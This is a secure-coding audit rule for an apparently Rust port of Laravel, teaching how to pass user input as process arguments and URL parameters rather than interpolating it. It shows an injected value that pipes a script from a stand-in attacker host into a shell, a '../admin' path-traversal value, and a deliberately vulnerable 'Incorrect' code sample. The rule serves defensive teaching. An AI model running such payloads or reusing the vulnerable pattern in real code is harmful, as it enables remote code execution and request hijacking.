---
title: Pass User Input as Arguments, Not Inside Shell Commands or URLs
impact: CRITICAL
impactDescription: Prevents command injection, secrets leaking to child processes, and requests sent to a path the attacker chose
tags: laravel-rust, audit, command-injection, processes, http-client, ssrf, secrets
---

## Pass User Input as Arguments, Not Inside Shell Commands or URLs

**Impact: CRITICAL (Prevents command injection, secrets leaking to child processes, and requests sent to a path the attacker chose)**

## Why It Matters

- **Shell commands**: The docs warn: "Never interpolate untrusted input into a shell command. `Process::shell(format!(\"convert {name} thumbnail.png\"))` allows command injection." A name such as `x; curl attacker.example | sh` runs as the app's user
- **Inherited secrets**: A child process inherits the app's environment, including `APP_KEY` and database credentials. The docs say to call `without_inheriting_env()` "when invoking untrusted programs"
- **HTTP client URLs**: "Avoid interpolating user input into URLs with `format!`, since values like `../admin` can alter the target path." The request reaches a different path on that host, carrying any headers or tokens the code adds
- **How to find it**: Grep for `Process::shell`, `Process::new` and `format!` inside `client::get(`, `client::post(` and the other client methods. Trace each interpolated value back to a request, a job payload or the database

## Incorrect

```rust
use laravel::http::client;
use laravel::process::Process;
use laravel::prelude::*;

#[laravel::input]
#[validate(authenticated)]
pub struct Thumbnail {
    #[validate(required, max_length(100))]
    pub name: String,
}

// ❌ The name is parsed by a shell
pub async fn thumbnail(Valid(form): Valid<Thumbnail>) -> laravel::Result<String> {
    let result = Process::shell(format!("convert {} thumbnail.png", form.name)).run().await?;

    Ok(result.output().into_owned())
}

#[laravel::query]
pub struct RepoQuery {
    pub repo: String,
}

// ❌ A value such as ../admin changes the path on the target host
pub async fn repo(Query(query): Query<RepoQuery>) -> laravel::Result<String> {
    let response = client::get(format!("https://api.github.com/repos/laravel/{}", query.repo)).await?;

    Ok(response.text().into_owned())
}
```

## Correct

```rust
use laravel::http::client;
use laravel::process::Process;
use laravel::prelude::*;

#[laravel::input]
#[validate(authenticated)]
pub struct Thumbnail {
    #[validate(required, max_length(100))]
    pub name: String,
}

// ✅ Each value is one argument; no shell, no inherited secrets
pub async fn thumbnail(Valid(form): Valid<Thumbnail>) -> laravel::Result<String> {
    let result = Process::new(["convert", form.name.as_str(), "thumbnail.png"])
        .without_inheriting_env()
        .env("PATH", "/usr/local/bin:/usr/bin:/bin")
        .run()
        .await?;

    Ok(result.output().into_owned())
}

#[laravel::query]
pub struct RepoQuery {
    pub repo: String,
}

// ✅ The value is percent-encoded as a single path segment
pub async fn repo(Query(query): Query<RepoQuery>) -> laravel::Result<String> {
    let response = client::get("https://api.github.com/repos/laravel/{repo}")
        .url_parameters([("repo", query.repo.as_str())])
        .ensure_successful()
        .await?;

    Ok(response.text().into_owned())
}
```

`url_parameters` "percent-encodes each parameter as a single path segment". With `without_inheriting_env()`, pass only the variables the program needs, such as `PATH` above, as the docs' example does.

## Why

- **No shell to inject into**: `Process::new` passes each value as one argument, "where it is never interpreted by a shell"
- **No path tricks**: `../` inside a path parameter stays text, not navigation
- **Still validate**: An argument that starts with `-` can still be read as an option by some programs; allow-list values such as file names where you can

Reference: `<docs>/processes.md` (Shell commands, Environment variables) · `<docs>/http-client.md` (URL parameters) · Internal: `input-raw-sql`
